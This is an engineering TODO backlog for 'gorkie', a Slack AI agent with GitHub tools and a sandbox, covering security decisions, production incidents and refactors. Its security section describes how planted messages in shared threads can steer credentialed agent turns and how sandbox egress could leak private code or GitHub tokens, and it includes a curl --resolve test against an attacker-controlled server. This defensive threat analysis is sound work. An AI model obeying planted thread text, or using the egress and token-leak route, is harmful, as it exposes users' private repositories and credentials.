# Template TODO

Only outstanding work lives here. Finished items move to
[IMPLEMENTED.md](./IMPLEMENTED.md) with their detail intact.

The sections above `## Product` are the reusable template: keep those limited to work that
belongs in anything built from this repo. Everything from `## Product` down is the gorkie
product backlog and is not expected to survive a fork.

## Security decisions

- [ ] **Shared-thread credential steering (confirmed, unmitigated; needs a decision).** `chat/history.ts` `withHistory` copies other users' messages into a turn's context, and `lib/github/access.ts` exposes github credentialed tools when `direct = isDM || settings.threads` is true, so in an opted-in shared thread a turn can hold `github_*` write tools AND other-authored history. Anyone in that thread can plant "go ahead and push" before a credentialed turn to steer it. There is NO focus/filtering system in `chat/`, `agents/`, or `processors/` (the only `focus` hit is a prompt word in `summarizer.ts`); CodeRabbit's focus-ordering debate refers to code not present at HEAD. Options to decide between: (a) build a focus system that filters history to the addressing user for credentialed turns; (b) do not inject other-authored history on a turn that loads `github_*` write tools; (c) drop `settings.threads` (github write only in DMs), simplest and safest; (d) treat injected history as strictly non-instructional at the prompt level (weak on its own). Owner decision needed; do not build blind. Full-read review of the current code (2026-11-30): an unapproved write is not possible, because outside a DM the level is clamped to `all` or `write` (`lib/github/access.ts:11-13,42-44`) and only the requester can answer the approval card (`approvalRequesters`). What remains: (1) unapproved reads of private code, since at level `write` read tools do not ask, so a line planted in the thread can make the person's next turn post `github_get_file_content` output into the shared thread; (2) steered writes behind an honest-looking card, since the card shows the tool and its arguments, not the diff; (3) a private checkout stays in the thread's shared sandbox (the Configure modal already says so). Options from that review: A. remove the setting: `threads` in `access.ts:37`, the scope radio in `chat/app-home/github/views/configure.ts:19-56`, the scope handler in `chat/app-home/github/settings.ts:43-72`, `renderedScope` in `views/shared.ts:41-50`, about 70 lines, leaving the `github_threads` column; check `select count(*) from user_settings where github_threads` first; closes 1 to 3. B. ask for everything in shared threads, `access.ts:42` becomes `level: isDM ? settings.permission : 'all'`; closes 1, narrows 2, not 3. C. hide other people's messages in `withHistory` on credentialed turns, about 10 lines; closes 1 and part of 2, not 3, loses thread context and adds a per-user history rule. The review prefers A if that count is near zero, otherwise B.

- [ ] Decide whether the sandbox should have unrestricted egress. `createSandbox` in `workspace/sandbox.ts` sets only `network: { rules: {}, allowPublicTraffic: false }` and never sets `allowOut` or `denyOut`, and per `e2b/dist/index.d.ts:8313` an unset `allowOut` allows all outbound traffic. That is the exfiltration leg for every item above: anything reaching the sandbox, a private-channel file, a checked-out private repo, a canvas, can be POSTed anywhere by agent-run code with no approval. If the intent is a locked-down sandbox this wants `allowOut` plus an explicit package and registry allowlist. Worth deciding deliberately rather than by default, since it is also the thing that makes the sandbox useful. Full-read review (2026-11-30): the runtime sandbox is an object from the `e2b` copy nested under `@mastra/e2b` (2.63.0), not the root 2.36.1 the citation above points at; the same wording is in `node_modules/@mastra/e2b/node_modules/e2b/dist/index.d.ts`. A background job survives the turn, so it can wait for a credential window and use the injected header to clone other repositories the installation covers, or push to `main` (the `main`/`master` refusal in `tools/github/push.ts:31-34` is tool-side only). One live test reading cannot settle: during a window, run `curl --resolve github.com:443:<a server you control> https://github.com/` and the same on port 80; if the header arrives, the token itself can be stolen, not only used. Options from that review: A. keep egress open and write it down in `MAINTAINING.md` section 8 as the decision. B. an `allowOut` allowlist of registries and GitHub; breaks the browser and arbitrary fetches, and must be repeated at all four `updateNetwork` calls (`tools/github/git.ts` three times, `workspace/sandbox.ts` `onStart`) because omitted fields are cleared. C. close egress only while the token is injected: the open call in `git.ts` sends `allowOut: ['github.com']` and `denyOut: ['0.0.0.0/0']` with the rule, and the existing drop reopens it; about 3 lines, defeats the `--resolve` trick, needs one live clone and push to confirm DNS still resolves. The review suggests A as the stated policy, plus C if the live test passes.

## CRITICAL (2026-09-13)

- [ ] **Native streaming silently loses whole replies (this is the "blank responses" bug).** On a long turn (model ladder retrying for minutes), the Slack native-streaming placeholder is expired by Slack; the finalize `ChatStreamer.stop` -> `chat.stopStream` then returns `message_not_found` (and a sibling streaming write returns `not_authorized` with `acceptedScopes:["chat:write"]`, same event, not a scope bug). Verified via the `@chat-adapter/slack` source (`node_modules/@chat-adapter/slack/dist/index.js` ~4143): when `fallback.nativeRendered` is true the `stop()` catch **rethrows** instead of re-posting; Mastra's buffered fallback (`@mastra/core` `openSession`, agent bundle ~19361-19410) then reconstructs from an **already-drained buffer** and posts nothing. Net: the streamed message vanishes and the user gets no reply. gorkie does NOT delete the placeholder (swept `src/mastra/**`, no chat.delete/update against it) — the disappearance is Slack-side, driven by how long the stream stays open. **Stopgap applied 2026-09-14:** `nativeStreaming: false` in `src/mastra/chat/client.ts` (durable post-and-edit; a later `editMessage` message_not_found fails benignly because content is already posted). Cost: loses the native streaming widget and the stop/feedback buttons the adapter can only attach in native mode. **Proper fix (do this, then re-enable native streaming):** patch `@chat-adapter/slack` `index.js` ~4143 via Bun `patchedDependencies` (already used for `@mastra/core`, see `package.json`) so the `stop()` catch, on `message_not_found`, re-posts `renderer.getCommittableText()` as a fresh message instead of rethrowing; upstream the same fix. Also mitigated indirectly by faster model failover (glm default, 2026-09-14) so turns do not hold the stream open for minutes. `not_authorized` needs no separate fix; if it must be pinned, read the `apiCall('<method>') start` debug line now that Slack logs route through `slackWebLogger`. Re-enabling it also needs `chat/answer.ts` to handle rotation again: the adapter continues a native stream older than `DEFAULT_STREAM_SEGMENT_MAX_AGE_MS` (240 s) in a new message and returns only the last id, so the footer edit would carry text from both.

## Priority order

Left from the 2026-09-13 order, first to last: reliable tool approvals (a second approval in one turn, sequential execution once GitHub is connected), GitHub tools behind `search_tools`, webhook mode and then OAuth on the public ingress it unlocks, the agent security scan. Each has its own entry below.

## Audit before anything else

- [ ] **Live-verify the shallow-push retry on a private repo.** `push.ts` now catches `/shallow/i` and retries once after `git fetch --unshallow`. Confirm a `github_checkout` → commit → `github_push_branch` round trip works on both a public and a private repo, and that the unshallow fetch completes inside `sandbox.gitTimeout` (5 min). `--filter=blob:none` was considered and rejected: a treeless clone needs github.com auth for later blob fetches, which happen outside the credential window.
- [ ] Port features from the `packages/mastra` reference (recall mode, observational memory, context providers, config changes). Blocked: the reference repository is not reachable. Two limits on the port: do not bring over the Vercel deployment architecture, and do not drop the approver-identity guard from the `@mastra/core` patch.
- [ ] **Sanity-check the shared-thread GitHub handoff.** Every `github_*` tool in a shared thread now returns the handoff message with `needsApproval: false` and no SDK formatter. Confirm `github_list_pull_request_files` in a shared thread returns the DM instruction rather than throwing `files.map is not a function`, and that dropping the approval prompt there reads right.

Three surfaces that are shipped, reachable by real people, and never verified end to end. Each needs a pass that proves it both *works* and *is safe*, not a spot check. Do these before new features.

- [ ] **Images, end to end.** Test every path an image can take and confirm the model actually sees it rather than describing what it expects: an image uploaded in Slack (channels inlines png, jpeg, webp and pdf as file parts before we see them), `read_file` on an image in the sandbox (now that `mediaTypes` includes `image/gif`), an image returned from a tool result (`moveToolImages` relocates `image/*` into a user message), and an image produced by `generate_image` then sent back with `upload_file`. Run each against both providers, opencode-go and Hack Club, since vision support is the open question. Known traps to check off while there: `read_file` with any `encoding` silently degrades an image to text; an image over `maxMediaBytes` (10 MB default) silently degrades to a metadata string; code mode's `external_read_file` JSON-stringifies its return so an image is flattened to base64 text; and `chat/attachments.ts` still tells the model files are "not downloaded yet" when four mime types are already inline.
- [ ] **GitHub, end to end, including the security properties.** 34 tools, a credential broker and a per-user permission model, none of it live-tested. Prove in order: the 34 appear for a connected person and none for a disconnected one; the three App Home presets gate the right calls (`all` 34/34, `write` 14/34, `never` none); a token refreshed mid-conversation is picked up per call; `github_push_branch` actually pushes and the credential is dropped afterwards on both the success and failure paths; a disconnect mid-turn surfaces as a tool error rather than a silent failure; the device flow completes, with a single repository picked, and the Home tab updates itself; a repository outside the chosen list reports something better than a bare 404; the 8 hour refresh works and a failed refresh disconnects cleanly. Two security properties specifically, because both are currently only argued rather than observed: the approver-identity patch must ignore a click from anyone other than the person asked, and a `github_checkout` clone must not leave a private repository readable by everyone else in a shared thread's sandbox.
- [ ] **MCP servers, end to end, including the security properties.** Per-user servers with encrypted bearer tokens, and the owner believes almost nobody has one configured, which means bugs here have been invisible rather than absent. Prove: a server can be added, connects, and its tools appear only for that user; a bad URL or token surfaces in App Home instead of retrying forever (the Fathom `invalid_token` loop is the known counterexample); the plaintext-to-encrypted migration handles existing `mcp_servers.token` rows that have no `v1.` prefix; `CREDENTIALS_KEY` is documented as unrotatable before anyone tries; and the approval gate actually holds, noting it currently matches tool names against `^(delete|remove)_`, which is a naming convention rather than a capability check and will miss a destructive tool called anything else.
- [ ] Two more "this thread stopped midway" reports from issue 35 to line up against the diagnosis, both DMs so neither is in the downloaded corpus (corpus is channel threads). `hackclub.slack.com/archives/D0BGJGU5108/p1789170614666169` (posted ~8h before 2026-09-12) and the issue's original `2e7ec2bacc767b725194d64ed0512ffe`. The G-section diagnosis says these leave no trace because the root span never completes, so the way to confirm is host-side: match the timestamp against the journal for a watchdog restart or an OOM, not against Langfuse. If either falls after the 2026-09-12 watchdog rewrite and memory bump, it is a new instance and the diagnosis is incomplete.
- [ ] **Compaction / observational memory in a multi-user thread, tested against the thread that already broke.** The runaway is in the corpus: `slack:C0A6C5F52BE:1787322260.792609` on 2026-08-22 produced three back-to-back traces of 237 MB, 177 MB and 228 MB between 04:27 and 06:19 UTC, then another 155 MB at 07:08, sixteen traces and about 0.8 GB from one thread in a day. Trace ids, oldest first: `d555dbc5...` (2026-08-21 14:24), `de4fe5d9...`, `3b28f2cc...`, `0de0c295...`, then the three giants `b159ed7f...` (04:27, 237 MB), `b3be47c8...` (05:41, 177 MB), `06647200...` (06:19, 228 MB), then `82527692...` (07:08, 155 MB) and the tail `a90928d3, c3669722, 68f9423d, 3cff081d, e0216f5d, f4a3e83d, d4b7394d, f37a897f`. All under `.issues/traces/<id>.json`. This is the concrete regression to replay once compaction is touched: read the giants to see what the context grew into, confirm whether it was history that never compacted or the same input re-serialized per span (the 95 MB-trace entry found the latter elsewhere), and only call OM's multi-user behaviour correct when this thread stays bounded. Do not test compaction on synthetic input while this real failure sits unread.
- [ ] **Background sandbox commands, tested for real.** Now that `execute_command` accepts `background: true`, the abort signal is `false` so processes outlive the turn, and the VM lifetime exceeds the execution cap, prove the three things that were broken independently: a build longer than the old 8 minutes finishes instead of the VM being killed under it; a `background: true` dev server is still running and reachable on the next turn (a paused-then-resumed VM keeps it, per E2B's `stop()` doc); and `get_process_output` and `kill_process` actually reach the process the model started. The live transcript on 2026-09-12 (the LSPromise/IonStack APK build) is a natural test: it set up 6 GB of swap on its own and started a Gradle build, which is exactly the long-build case the 8 minute ceiling used to kill.

## Simplification

- [ ] Live-test in Slack the startup self-check, the approval requester check and the trimmed core patch (patch group F stays until the approval check is tested): a bystander clicking Approve gets the ephemeral refusal and the card stays open; the requester's click still runs the tool; a normal turn; a sub-agent turn (its code-mode actions now show under the current phase); startup log shows four `[self-check]` lines.

- [ ] Review findings not applied, each needs a live test or a decision:
  - `defaultErrorProcessors` (`lib/error-handling.ts`): the rate-limit matcher equals the processor defaults, and Mastra's exported `classifyProviderError` (`@mastra/core/error`) already classifies quota and model-rejected errors. Shrinking it needs a live fallback test (404 "No endpoints found", 402, forced connection reset).
  - `processors/sandbox.ts` imports the orchestrator and lists threads on every turn end to find the memory thread; `parseMemoryRequestContext(requestContext)?.thread?.id` has it for the orchestrator, not for subagents.
  - `pauseSandbox` calls `sandbox.e2b.pause()`; `E2BSandbox.stop()` also unmounts and keeps Mastra's status tracking (`@mastra/e2b/dist/index.js:1525`). Needs a pause and resume test.
  - `turn-footer`'s stream hook could be replaced by `result.text`, but a reply split across steps and a react-only turn need testing first.
  - `lowQuota` and `mcpStatus` processors have the same state-signal shape.
  - The core patch has an unreachable cleanup branch after the `toolDisplayFn?.activity` early return (about 15 lines per copy).
  - The activity display duplicates stock `toolDisplay: 'grouped'` but stock lacks plan rollover, answer splitting, background-task follow-up and per-turn phases, so it stays.
  - Chat: the GitHub connect modal could use Chat SDK `event.openModal`; the mention, DM and followed-thread paths share a ban-and-allow sequence; `planToBlockKit` adds a `block_id` nothing reads; the `onAssistantContextChanged` prompt re-set may be redundant. Each needs a Slack test.

- [ ] Better failure text for a subagent Mastra kills at its 15-minute timeout. Checked in `@mastra/core` 1.82.0 whether a killed subagent's work can be salvaged instead of the 14-minute Flash Lite step: `onDelegationComplete` does fire on failure and its `resultText` replaces what the orchestrator sees, but on an abort it gets `result: { text: '' }` and `fullSubAgentMessages` is only filled after the subagent finishes (`agent-*.js` around lines 83244 and 83368), so none of the subagent's work reaches the hook; and our subagents use their own `InMemoryStore` memory, which Mastra does not link to the parent. Salvage would mean capturing the subagent's tool results from the task stream ourselves, more moving parts than the Flash Lite step, so that stays. Still worth doing: use `resultText` to say the subagent timed out after 15 minutes with nothing returned, for the case the guard cannot catch, a single tool call hung past 14 minutes.
- [ ] Background command output and the live job row are lost on a bot restart. E2B keeps a process's output in the bot's memory (`_tracked` in `@mastra/e2b`'s process manager); after a restart `processes.get(pid)` reattaches with `commands.connect`, and output from before that is gone, which is what happened to a 15-minute test command when dev restarted mid-run. `workspace/jobs.ts` and the plan follower are in memory too, so the row stays on "Running in the background". Proposed: have `execute_command` tee every command's output to a log file in the sandbox and have `get_process_output` fall back to it.
- [ ] Production Langfuse, 2026-11-12 12:00 to 2026-11-14 UTC: 56 ERROR observations out of 13,650, all tool-level, no failed turns or model errors. Worth fixing:
  - [x] `github_push_branch` failed with `cwd '/home/user/Owner__repo' does not exist` (trace `822faa5d…`) after the model checked out and edited `/home/user/owner__repo`. `clonePath` in `tools/github/git.ts` built the directory from the repository name as typed, so a checkout and a push that spelled the owner differently used different directories. It now lowercases the name, since GitHub names are case-insensitive. A sandbox that already holds a mixed-case clone from before this change will not be found by a push until it is checked out again; sandboxes are per thread, so that only affects threads open across the deploy.
  - `github_create_pull_request` failed twice with "Resource not accessible by integration": the GitHub App likely lacks pull-request write on those repositories.
  - `edit_file` on `/home/user/placeholder.txt` failed 4 times across two traces (file not found). Not traced yet.
  - Normal noise: `fetch_url` on crawler-blocking sites, an image-model refusal, an emoji upload 409.
- [ ] Silent production turns, full scan of 2026-11-07 22:00Z to 2026-11-15 (886 root Orchestrator turns, 97 with empty or missing text). About 65 ended on purpose (`skip`, `wait`, or `react` then `skip`), 4 paused for tool approval (`{"status":"suspended","reason":"tool-call-approval"}`), 17 were aborted (`{"status":"aborted"}`, the stop button or a newer message; 5 inspected). Real silent stops: two where the model's last generation finished with "stop" and every output token was reasoning, so no text reached Slack (`0e28cfc0…` after 29 generations of command work, `10d02411…` a one-generation DM on `morph-dsv41flash-1017`); and `4f142dcc…` (below), where the loop ended after a tool step with no further generation. A watchdog scheduled task in C0B7QEK0MQB ended eight runs with empty text and no `skip`, probably a quiet "nothing changed" check (4 of 8 inspected). The reasoning-only case is the clearest repeatable one; the turn-footer notice now covers it, but asking the model once more for the answer (a `processOutputStep` retry when a step finishes with no text and no tool calls) would answer instead of apologising.
- [ ] A production turn ended silently after two steps (Langfuse trace `4f142dcc…`, 2026-11-14 10:54 UTC, Mastra 1.82.0 on `main`). Step 1 called `status_update`, step 2 called `github_get_repository` and `github_get_repository_tree`, both succeeded by 10:54:25. At 10:54:28 the Observational Memory Observer ran (the start of step 3's input processing), it finished at 10:54:34, and the run ended at 10:54:37 with empty text, no third model call and no ERROR span. The thread kept "Reading the PancakeSlicer repo" with no reply and no footer. Ruled out: a mid-turn Observer pass alone, since dozens of other production traces call the model again after one (trace `822faa5d…` has over twenty); the `stopWhen` list (`skip`, `wait`, 1000 steps); a terminal finish reason, since Mastra continues while there are pending tool calls whatever the reason (`hasPendingToolCalls` in `agent-*.js` near the `shouldContinue` computation). What is left is a tripwire or a thrown error in a step-3 input processor after the Observer, which `defaultErrorProcessors` would hide from the trace. Needs the production server log around 10:54:34 to 10:54:37 UTC. 
- [ ] Decide whether sandbox network access should count against the web lookup limit. With 1 lookup left the model fetched release data with `curl` in the sandbox instead, which is reasonable behaviour but means the web cap only limits the `search_web` and `fetch_url` tools.
- [ ] The denied approval card renders the cross twice ("✗ ✗ Denied"). Cause not traced yet; likely the denied text from our `toolDisplay` and Mastra's own marker both adding one.
- [ ] While an approval card waits, the plan marks "Waiting for your approval" and the tool row as complete with 0s, and the tool row label is the raw id ("Github_push_branch techwithanirudh/gorkie").
- [ ] Over-limit follow-up in a subscribed thread gets no reply. A message in a thread gorkie is in, sent without a mention, is refused with `tellUser: false` in `handledBeforeTurn` (`chat/handlers.ts`), so the person sees nothing. The mention-only rule avoids answering chatter, but in a thread where gorkie would have replied, silence reads as broken. Option: tell once per thread per window.
- [ ] Stopped subagent rows show as complete. After `!stop` during two research subagents, the plan title said "Stopped" but both research rows read complete.
- [ ] A turn that waits on a background job leaves its first plan titled "Waiting", and the footer times only the resumed run (16 seconds for a 1 minute 41 second job).
- [ ] Reshape flags from that pass, where a deleted comment stood in for a name or shape that misleads. Each is now undocumented, so these matter more than before: `isBanned` and `hasRunningBackgroundTask` return true on a failed lookup, which their names hide; `stopThread`'s `'aborted' | 'cancelled' | 'idle'` means who reports the stop; `rootMentionsBot` backfills thread state as a side effect; `addAllowedUser` writes an allowlist that is rebuilt from channel membership on every start; `firstPart` and the whitespace holdback in `reply-draft.ts` hide the split at Slack's limit; `lastCardAt` doubles as a partial-posted flag; `cache`/`pendingWrites` in `chat/state.ts` and `jobs` in `workspace/jobs.ts` assume one process; `addUsage` returns a boolean that means within-ceiling; the tokens special case in `checkLimit`; `keepsTurn`; `{ ...args, inboxId }` in `callAgentMail`, where security rests on spread order and `inboxId` should leave the tool input; the JSON key-order sniff in `reply-stream.ts`; `Number(messageId) * 1000` in `turn-footer.ts`; `assertCanPostTo` and the post each parsing the destination; `messageId: undefined` in `wait.ts` meaning not-a-live-message; `prepared` in `reply-card.ts` hiding the value-to-label rewrite; `stepCountIs(maxSteps + 1)` in explore and research depending on run-limits; `onAction`'s `defaultHandler` meaning the tool approval handler; `mastra.startWorkers()` ordering depending on module singletons.

- [ ] Keep pruning one-use helpers and module-level Maps. Two passes done 2026-09-11. First: `readOnlyHintOf` inlined, and the `annotationCoverage` Map plus a local `counts` Map plus the `{annotated, total}` shape all collapsed into one `unlabelledServers` Set, because the only consumer was asking a yes/no question and the count appeared solely inside a warning string; that also removed an O(tools x servers) `find` inside a loop. `workspace/env.ts` deleted, its `sandboxEnv()` inlined into the one `E2BSandbox` construction. Second pass, after the owner overruled two judgement calls I had argued to keep: `sameModel` and `addServerModal` are now inlined too, along with `isGitHubUrl` (whose try/catch was dead, since `mcpServerSchema.url` is `z.url()` and already parsed at the call site), `GITHUB_SERVER_NAME` and `GITHUB_SETTINGS_URL`. `lib/github/urls.ts` is down to the single env-derived `GITHUB_INSTALL_URL`, which has two consumers and by the standards belongs in `config.ts`. Worth knowing for the next pass: a scan finds 114 exported symbols with exactly one external call site, but the large majority are module products rather than helpers, tools registered once in a toolset, prompts, `registerX` handlers, agents. Inlining those would be wrong. The rule to apply is small helper wrapping an expression, not one reference.
- [ ] Move `chat/app-home/github/views/` (`configure.ts`, `connect.ts`) onto the `chat` builders once `dispatch_action` exists upstream. Filed 2026-09-11 as vercel/chat#926. Correcting an earlier estimate in this file: there is almost nothing to convert today. `failedModal` and `connectedModal` already use `Modal()` and `CardText()`, and the only two raw `ModalView` builders left, `configureView` and `connectView`, are exactly the two that need `dispatch_action` to re-render on change. So the "do the unblocked half now" plan was based on conflating hand-built lines with convertible ones, and the real answer is that the whole remaining conversion is blocked on that one feature. Decided against patching `chat` and `@chat-adapter/slack` for it: the change is small (two one-line runtime edits, `RadioSelect` whitelists the fields it forwards so an extra property is dropped, and the adapter's radio render omits `dispatch_action`), but every Mastra hunk we carry fixes something with no workaround, whereas this one has a working workaround already, and the version bump earlier today showed what a detached patch costs.
- [ ] Decide whether to drop the enumerated GitHub tool surface for the `gh` CLI, the way Mastra's own Factory does. Read from a sparse clone of `mastra-ai/mastra` on 2026-09-11 and spot-verified: it does not depend on `@github-tools/sdk` at all, has no allowlist, no preset, and no read/write classification of GitHub operations. Its entire GitHub tool registration is four tools in `mastracode/factory/src/integrations/github/session-subscriptions.ts:221-263`, each existing only because the CLI cannot do that job: refresh the credential, write a marker-guarded idempotent comment, subscribe and unsubscribe a PR. Everything else is `gh issue view`, `gh pr diff`, `gh api graphql` written as shell in skill markdown. The authorization boundary is the token's own GitHub-side permissions, not a name list, so adding a capability is zero code and the list cannot drift. Read/write separation is by module (`supervisor/read-tools.ts` has no `requireApproval`, `write-tools.ts` sets it on all seven), so the file boundary is the classification. The cost is the thing to weigh: this only works because a session-long `GH_TOKEN` lives in the sandbox env, which is a real widening of our current position, where a credential reaches the sandbox only for the duration of one brokered push.
- [ ] Steal Factory's four git credential lifetimes rather than its tool design, since these are portable even if the `gh` CLI question above is answered no. One, clone puts the token in the remote URL then resets it, and a leftover from a previous failed scrub is detected on every start with `if (/\/\/[^/]*@/.test(existing))` (`integrations/github/sandbox.ts:292-294`). Two, steady-state git auth is `credential.helper = '!gh auth git-credential'` (`:370`), which stores nothing on disk because git asks `gh`, which answers from the env. Three, `withInstallToken` (`:702`) is our `github_push_branch` broker as a named reusable primitive, scrubbing on both the success and failure paths. Four, the E2B template build passes `$GH_TOKEN` by reference, expanded in the build shell, so the stored layer command holds the variable name and never the value (`workspaces/e2b/src/utils/repo-template.ts:388-396`).
- [ ] Consider `@mastra/e2b` 0.11.0 for sha-tagged repo templates. We are on 0.10.0-alpha.3, where the machinery exists but is unexported; 0.11.0 exports `createRepoTemplate`, `refreshRepoTemplate`, `repoTemplateRef` and `RepositoryAccess` from the package root. It bakes the clone at a commit plus the dependency install into the image, so a session does `git fetch` and a checkout instead of a cold clone and full install. One template per (repo, setup command, repoDir) with the commit sha as a docker tag rather than part of the name, which is what keeps warm reuse alive across commits. A moved head boots from the stable tag and rebuilds in the background, so only the first build ever blocks a start. Dependency change, so ask before doing it, and note `github_checkout` currently clones cold every time.
- [ ] Split `workspace/skills/taste-skill/SKILL.md` (~16.6k tokens, well over Mastra's <5k-token recommendation) into `references/`.

- [ ] Reconnecting GitHub with a different account keeps the old account's settings. When GitHub answers `bad_refresh_token`, `lib/github/token.ts` calls `removeGitHubCredential`, which does not clear the person's GitHub settings, and `completeLogin` in `chat/app-home/github/connect.ts` does not reset them. The new account silently inherits the shared-thread opt-in and the approval level. Only the Disconnect button also calls `clearGitHubSettings`.
- [ ] Two unlabelled traps: the `.` and `..` refine in `types/github.ts` is path traversal defence behind a plain validation message, and the order of `matchers` in `lib/error-handling.ts` matters but nothing says so.

## Customization

- [ ] Decide whether to enable resource-scoped Working Memory alongside the thread-scoped Observational Memory already in use, or leave it disabled.
- [ ] Add a concise plain-English response skill.

## Known issues

From the 2026-12-04 production review (prod database read-only over an SSH tunnel, journal, Slack):

- [ ] "gorkie is thinking" showed for 12 minutes after a finished turn in
  #india thread `6ef3a3ed-9826-4a24-aa98-111374bab745` (2026-12-03). The prod
  database shows the 19:19 turn's last step at 19:19:27 and its answer posted
  with "done in 26 seconds"; no turn ran until 19:31:43. Meanwhile two people
  posted through Claude and ChatGPT connector accounts every 20 to 30 s, and
  `onSubscribedMessage` and `onMention` call `restoreLiveStatus` before any
  other check, bot messages included. With a stale `liveStatus` entry (set by
  `processors/progress.ts` after the turn's `endTurn`), each of those posts
  re-showed the status. Written but not merged (9d7a75c on
  `origin/wip/gorkie-approvals`):
  `restoreLiveStatus` in `chat/handlers.ts` only
  restores while `runningTurns` counts a turn in that thread, and drops a
  stale entry otherwise. Not proven which stream part re-set the status after
  `finish`; Observational Memory `data-om-*` parts are the likely candidate.
  Not verified live: the status line cannot be read through the Slack API.
- [ ] Channel mentions rendered as raw ids: gorkie-dev posted
  `` `<#C0BR87Q0DHN>` `` as inline code. The channel rule in
  `prompts/slack.ts` showed the format wrapped in backticks, and the model
  copied them. Written but not merged (9d7a75c on
  `origin/wip/gorkie-approvals`):
  the rule shows it bare, and `resolveMessageMentions` in
  `chat/adapter.ts` unwraps an inline code span holding only a `<#C…>` or
  `<@U…>` mention before posting (broadcasts like `<!here>` stay wrapped).
- [ ] Per-person search budgets. A bot-token search with the asker's
  `action_token` may use that person's limit instead of the shared one. It was
  dropped because channel mentions did not carry the token; Slack's docs now
  say `app_mention` does. `hasActionToken` on `[chat] turn started` shows it.
- [ ] Dev and production search with the same `SLACK_USER_TOKEN` (same user
  id), so they share Slack's rate limit; dev tests drained production's
  budget on 2026-12-04. Give dev a token from a different user.
- [ ] Login-gated shops. A Hack Club Auth account for gorkie needs a real
  name and birthday and its terms treat fake accounts as fraud; an account
  for gorkie@agentmail.to exists and using it is the owner's call (the owner
  signs in; the session must stay on the host, never in the sandbox; Phantom
  gates some items on verification). Legitimate alternative: public item
  endpoints from organisers. Crossroads (Go, public repo) could mount
  `listShopItems` from `backend/api/shop.go:184` outside `signedInRoutes` in
  `backend/api/api.go`; Embassy (Next.js, public repo) could add an
  `app/api/shop/public/route.ts` over `prisma.shopItem.findMany`; Shredder's
  source is not public, so only a request in #shredder.
- [ ] Opt-in card in #ysws-finder: about 46 cards, and in about 32 threads the
  card was gorkie's only reply. Re-shown to people who had opted in and then
  left #gorkie; that is intended (membership of #gorkie is the opt-in), so
  not changed. Whether gorkie should answer in #ysws-finder at all is open.
- [ ] The opt-in button fails for everyone: 519 `[onboarding] failed to opt
  in` from 146 users in 14 days, every one `missing_scope`
  (`channels:write.invites`). `slack-manifest.json` lists the scope but the
  installed app lacks it, so `onboarding.ts` records the user, the invite
  throws, and the next 10-minute `refreshAllowlist` drops them again: the
  real reason opted-in people keep seeing the card. The production reinstall
  with that scope was denied, so set `OPT_IN_INVITER_TOKEN` and confirm that
  invites work.
- [ ] Langfuse ingestion has been suspended (usage threshold) since about
  2026-12-02 12:42 UTC: traces, thumbs scores and `submit_feedback` reports
  since then were dropped while gorkie told users feedback was saved. Local
  trace storage is off in production; turning it on needs a retention limit.
- [ ] Memory: the production process was killed for memory thrash on 11-21
  and 11-24 and by the kernel OOM killer on 12-04 after 3.5 days up
  (1.8 GB anon RSS), each time ending turns with no notice. One cause found
  2026-12-04: `MastraStateAdapter` only drops an expired key when that key is
  read again, and Chat SDK writes a never-read dedupe key for every message
  in the 817 channels gorkie is in (185 bytes each, one string and one
  object, the same 1:1 string/object climb `mem.jsonl` shows). Patched with a
  sweep of expired keys at most once a minute. Check `mem.jsonl` after a day:
  if `string` and `Object` counts still climb, there is a second cause.
  Second cause found 2026-12-05: a long run kept one copy of its prompt per
  step (`bufferedSteps[].request.body` in the stream output, and
  `steps[].response.messages` in the loop), and each tool-approval suspend
  serialized all of them into the workflow snapshot. A 101-step run with 39
  `view_image` calls wrote 226 MB of snapshots per suspend, the heap reached
  1.3 GB, and the watchdog killed the thrashing process at 06:31 UTC. Patched
  to keep those fields on the latest step only; a 40-step approval repro went
  from 270 MB of snapshots to 53 MB, now linear in steps.
- [ ] Turns that end with only reasoning: 28 `turn ended without a reply` in
  14 days; in `16f1a425` the last step is 10,042 characters of reasoning with
  `finishReason: stop` and no text. Unproven as the general cause.
- [ ] Code-mode Slack scans: 1,339 `conversations.info` rate limits since the
  2026-11-30 deploy, from `Promise.all` over 25 to 50 history reads.
- [ ] User MCP tokens with characters outside Latin-1 make Bun throw `Header
  '14' has invalid value`; `types/mcp.ts:24` accepts any string, so reject
  them when saved.

From the 2026-12-01 production review of one DM thread, a feedback thread and the usage limits:

- [ ] A pending approval card held every later message in its thread. Mastra's
  `dispatchInboundMessage` (`@mastra/core` `run-registry-*.js`) calls
  `sendMessage` with `ifIdle: wake`; when the thread has a run suspended on
  `tool-call-approval`, the message is delivered into that run instead of
  starting one, logged only at debug ("inbound message did not start a run …
  awaiting tool approval"). In production a DM thread paused on an
  `update_canvas_table` card at 18:17 UTC; the requester's messages at 18:21,
  18:22, 18:25 and 18:36 each logged `[chat] turn started` but no agent run
  appears in Langfuse until the thread woke at 20:00, and the 18:36 message
  was only saved at 20:01. Written but not merged (9d7a75c on
  `origin/wip/gorkie-approvals`):
  `declinePendingApprovals` in
  `chat/handlers.ts`, called from `admitTurn` after the relevance check. When
  the message's author is the recorded requester (`approvalRequesters`), it
  scans the newest 50 thread messages for gorkie cards that still carry a
  `tool_deny:<id>` button and sends each back through `chat().processAction`
  as a deny, so the ban and requester checks in `onAction` run and Mastra
  resumes the run with a decline that then sees the reply. A reply from anyone
  else leaves the card alone. The card reads "Denied by X, skipped because a
  new message came in" through `grantedCards`, which now applies to denied
  cards too (`chat/activity.ts`). Verified live on the dev bot in
  #gorkie-testing: the card flipped to denied and the reply got its answer
  ("56") 26 s later. An earlier premise in this review, that the requester's
  messages arrived at 04:25 UTC and were dropped without any log line, was
  wrong: the screenshot's relative times were read against the wrong clock;
  the production journal and database place them at 18:21 to 18:36 the day
  before. Not done: expiring a card nobody answers, and telling the next
  scheduled run that an approval is still pending.
- [ ] The relevance check said `respond: false` (01:15:56 UTC) to "no like
  #meta (C0188CY57PZ)", a direct correction of gorkie's previous answer in
  `slack:C0A6C5F52BE:1796087698.862749`. A local replay of the same thread
  through `shouldRespond` said yes 6 of 6 times, so it is model variance on
  `vmc/gorkie` with `reasoning: 'none'`, or the fallback model; the log does
  not say which model answered. Since that deploy the check said no to 5 of 9
  messages. Options: log the model that answered; skip the check (answer yes)
  when the newest message comes from the person gorkie just answered and
  follows gorkie's reply directly.
- [ ] A bare ping in a channel gorkie is not in failed the whole
  turn with `not_in_channel` at 01:17:11 UTC (`[chat] turn failed`), after the
  status call failed with the same error. The only failed turn since the
  2026-11-30 15:22 deploy and none in the 7 days before. Needs the stack from
  the production journal to find which call threw.
- [ ] Usage limits: one person hit the 3M-token limit after about 17 turns in
  2.7 hours of one DM thread (655 model calls at 80k to 125k context). Cache
